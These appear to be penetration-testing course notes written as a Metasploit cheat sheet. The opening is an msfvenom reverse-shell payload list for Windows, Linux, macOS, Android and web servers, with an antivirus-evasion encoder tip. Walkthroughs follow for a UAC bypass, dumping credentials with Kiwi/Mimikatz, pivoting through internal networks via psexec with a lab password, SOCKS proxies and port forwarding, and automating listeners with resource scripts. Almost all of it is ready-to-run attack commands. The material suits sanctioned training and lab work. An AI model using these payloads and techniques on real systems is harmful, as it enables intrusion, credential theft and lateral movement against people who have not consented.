# 🧨 msfvenom Reverse Shell Payloads (Cheat Sheet)

> Replace `<LHOST>` with your IP (e.g. `tun0`, `eth0`), `<LPORT>` with the listener port

---

## 🪟 Windows Reverse Shells

### ✅ Raw CMD Reverse Shell
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o rev.exe
```

### ✅ Meterpreter Reverse TCP
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o meterpreter.exe
```

### ✅ HTTPS (encrypted channel)
```bash
msfvenom -p windows/meterpreter/reverse_https LHOST=<LHOST> LPORT=<LPORT> -f exe -o revhttps.exe
```

### ✅ Staged vs Stageless:
- **Staged**: `windows/meterpreter/reverse_tcp` (small payload, loads second stage)
- **Stageless**: `windows/meterpreter_reverse_tcp` (larger, all-in-one)

---

## 🐧 Linux Reverse Shells

### ✅ Raw Bash shell (shellcode)
```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o rev.elf
```

### ✅ Meterpreter shell
```bash
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o met.elf
```

---

## 🍎 macOS Reverse Shells

### ✅ macOS x64 shell
```bash
msfvenom -p osx/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f macho -o rev.macho
```

---

## 📱 Android Reverse Shell

```bash
msfvenom -p android/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -o rev.apk
```

---

## 🔢 Web Payloads

### ✅ ASP (Windows IIS)
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f asp -o shell.asp
```

### ✅ PHP
```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.php
```

### ✅ JSP (Tomcat, etc)
```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -o shell.jsp
```

### ✅ WAR (for Tomcat WAR upload)
```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f war -o shell.war
```

---

## 🪵 Windows Powershell Reverse Shell (encoded)

```bash
msfvenom -p windows/x64/powershell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f psh -o shell.ps1
```

---

## 💣 Encoders (optional, may evade AV)

Add `-e` and `-i`:

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -e x86/shikata_ga_nai -i 3 -o encoded.exe
```

---

## 💡 Listener Command (Metasploit)

```bash
msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <LHOST>
set LPORT <LPORT>
run
```

---

## 🧠 Pro Tips

- **File format (`-f`)**: `exe`, `elf`, `macho`, `ps1`, `asp`, `php`, `raw`, etc
- **Stageless payloads**: end in `_reverse_tcp` (no `/`)
- **Staged payloads**: contain `/reverse_tcp` (require handler)

****

# 🔍 21.3.2 – Post-Exploitation Modules in Metasploit

## 🎯 Goals
- Use **Metasploit post-exploitation modules** to:
  - Bypass UAC
  - Gain high-integrity shells
  - Load advanced extensions like **Kiwi** (Mimikatz)

---

## ⚙️ Setup: Get a Low-Integrity Session

```bash
# Already gained a session as user offsec (admin but medium integrity)
meterpreter > getuid
meterpreter > ps
meterpreter > migrate <OneDrive.exe PID>
```

---

## 🔎 Confirm Integrity Level

```powershell
Import-Module NtObjectManager
Get-NtTokenIntegrityLevel
```

> 🟡 Should return: `Medium`

---

## 📚 Background Session and Search UAC Bypass Modules

```bash
meterpreter > bg
search uac
```

> ✅ Good one: `exploit/windows/local/bypassuac_sdclt`

---

## 🚀 Bypass UAC with `bypassuac_sdclt`

```bash
use exploit/windows/local/bypassuac_sdclt
set SESSION 9
set LHOST 192.168.119.4
run
```

### 🧠 Result
```bash
# New high-integrity Meterpreter session opened
meterpreter > getuid
```

---

## 🔐 Confirm High Integrity Level (again)

```powershell
Import-Module NtObjectManager
Get-NtTokenIntegrityLevel
```

> 🟢 Should return: `High`

---

## 🧪 Load Kiwi (Mimikatz Capabilities)

```bash
meterpreter > getsystem  # Ensure SYSTEM context
meterpreter > load kiwi
meterpreter > creds_msv
```

> 🧠 Dumps NTLM / SHA1 creds from memory  
> ✅ Works only with SYSTEM privileges

---

## 🛠️ Kiwi Commands Highlights

| Command             | Purpose                                      |
|---------------------|----------------------------------------------|
| `creds_msv`         | Dump LM/NTLM hashes                         |
| `lsa_dump_secrets`  | Dump LSA secrets (needs SYSTEM)             |
| `wifi_list`         | List current user's saved WiFi credentials  |
| `dcsync_ntlm`       | Get NTLM hash from Domain Controller (if applicable) |
| `golden_ticket_create` | Forge TGT (Kerberos attacks)              |

---

## ✅ Summary

| Task                            | Tool / Module                         |
|----------------------------------|----------------------------------------|
| Confirm integrity level          | `Get-NtTokenIntegrityLevel`            |
| Bypass UAC to High Integrity     | `bypassuac_sdclt` module               |
| Dump credentials post-UAC bypass | `load kiwi` + `creds_msv`              |
| Gain SYSTEM before running Mimikatz | `getsystem`                         |

---

## 📌 Pro Tips

- Always **background sessions** before launching post modules.
- `SESSION` must point to a live Meterpreter session.
- UAC bypass = useful when you’re **admin** but not yet **elevated**.
- Use `run -j` with modules to launch in the background.

# 🛰️ 21.3.3 – Pivoting with Metasploit

## 🎯 Objectives
- Discover dual-NIC systems
- Add routes to internal networks
- Use **Metasploit modules** to pivot and compromise deeper targets
- Create **SOCKS proxy** and use `proxychains`
- Setup **port forwarding** with `portfwd`

---

## 🧾 Step-by-Step

### 1. 🖧 Discover Internal Network Interface

```cmd
ipconfig
```

> Dual interfaces:
- `192.168.50.223` (external)
- `172.16.5.199` (internal)

---

### 2. 🧠 Add Manual Route from Metasploit

```bash
meterpreter > bg
route add 172.16.5.0/24 12
route print
```

---

### 3. 📦 Scan Internal Host

```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS 172.16.5.200
set PORTS 445,3389
run
```

> ✅ Host `172.16.5.200` has 445 and 3389 open

---

### 4. 🧬 Use psexec with Bind Shell Payload

```bash
use exploit/windows/smb/psexec
set SMBUser luiza
set SMBPass BoccieDearAeroMeow1!
set RHOSTS 172.16.5.200
set payload windows/x64/meterpreter/bind_tcp
set LPORT 8000
run
```

> 🎯 Successful bind shell over internal route!

---

## 🛠️ Optional: Use `autoroute` Module

```bash
use post/multi/manage/autoroute
set SESSION 12
run
```

> ✅ Automatically discovers internal routes via Meterpreter

---

## 🧰 Create SOCKS Proxy for External Tools

```bash
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set VERSION 5
run -j
```

📝 Edit `/etc/proxychains4.conf`:

```
[ProxyList]
socks5 127.0.0.1 1080
```

### 🖥️ Use GUI Tools over Proxy

```bash
sudo proxychains xfreerdp /v:172.16.5.200 /u:luiza
```

---

## 🔁 Use `portfwd` Instead of Proxychains

```bash
meterpreter > portfwd add -l 3389 -p 3389 -r 172.16.5.200
```

Then on host:

```bash
sudo xfreerdp /v:127.0.0.1 /u:luiza
```

---

## 📌 Summary Table

| Task                              | Tool / Module                           |
|-----------------------------------|------------------------------------------|
| Add manual route                  | `route add`                              |
| Auto-route discovery              | `post/multi/manage/autoroute`            |
| Port scan internal system         | `auxiliary/scanner/portscan/tcp`         |
| Compromise via SMB                | `exploit/windows/smb/psexec`             |
| SOCKS proxy to tunnel traffic     | `auxiliary/server/socks_proxy`           |
| Port forward specific services    | `portfwd add -l -p -r` inside Meterpreter |
| GUI access to internal via RDP    | `xfreerdp` via `proxychains` or localhost |

---

## 💡 Tips

- Use `bind_tcp` for pivot payloads; reverse shells won't work unless the internal target has a route back.
- Always check with `route print` before scanning or pivoting.
- Chain pivots if the second host also has internal access.

# ⚙️ 21.4 – Automating Metasploit with Resource Scripts

## 🎯 Learning Objectives
- Understand **resource scripts** in Metasploit
- Automate listeners, post-exploitation, and pivoting
- Leverage built-in `.rc` scripts and customize them

---

## 📜 What Are Resource Scripts?

Resource scripts (`.rc` files) are text files that contain **Metasploit console commands** and optional **Ruby** logic to automate tasks.

✅ Benefits:
- Saves time on repetitive actions
- Customizable and reusable across engagements
- Can chain commands or modules
- Supports `AutoRunScript`, global vars, and job control

---

## ✍️ Example: Listener Resource Script

**🛠️ File:** `listener.rc`

```bash
use exploit/multi/handler
set PAYLOAD windows/meterpreter_reverse_https
set LHOST 192.168.119.4
set LPORT 443
set AutoRunScript post/windows/manage/migrate
set ExitOnSession false
run -z -j
```

📌 Breakdown:
- `use` – Activate multi/handler
- `set PAYLOAD` – Non-staged HTTPS Meterpreter
- `AutoRunScript` – Automatically migrate to `notepad.exe`
- `ExitOnSession false` – Keep listener alive
- `run -z -j` – Run in background, don’t interact

---

## ▶️ Run It!

```bash
sudo msfconsole -r listener.rc
```

Expected output (partial):

```bash
[*] Started HTTPS reverse handler
[*] Session ID 1 ... AutoRunScript 'post/windows/manage/migrate'
[*] Spawning notepad.exe process to migrate into
[+] Successfully migrated into process 5340
```

---

## 💡 AutoRunScript Tip

Use `show advanced` on payload/module to check for available advanced options like:

```bash
set AutoRunScript post/windows/manage/migrate
```

---

## 🔍 Built-in Resource Scripts

📁 Path: `/usr/share/metasploit-framework/scripts/resource`

```bash
ls -l /usr/share/metasploit-framework/scripts/resource
```

📂 Examples:
- `auto_brute.rc`
- `autoexploit.rc`
- `auto_pass_the_hash.rc`
- `portscan.rc`
- `smb_checks.rc`

✅ Always **review scripts before running**, especially on client networks.

---

## 🌍 setg vs set

| Command | Scope       | Use Case                         |
|---------|-------------|----------------------------------|
| `set`   | Local/module | Affects current module only      |
| `setg`  | Global       | Affects **all** modules globally |

```bash
setg RHOSTS 192.168.50.0/24
unsetg RHOSTS
```

---

## 🧠 Use Cases for `.rc` Scripts

✅ Automate common tasks like:
- Listener setup
- Payload generation
- Pivot routes
- UAC bypass or privilege escalation
- Hash dumping
- Post-exploitation migration

---

## 🔚 Summary

| Feature           | Usage                                |
|-------------------|---------------------------------------|
| `.rc` scripting   | Automate Metasploit modules/logic     |
| `AutoRunScript`   | Chain post modules after session      |
| `run -z -j`       | Background execution as job           |
| Built-in scripts  | Located in `/usr/share/.../resource` |
| `setg`            | Global variable config across modules |

---

## 🚀 Example Workflow
1. Setup `listener.rc`
2. Launch with `msfconsole -r listener.rc`
3. Execute payload on target
4. Session opens, auto-migrates
5. You're ready to operate stealthily!

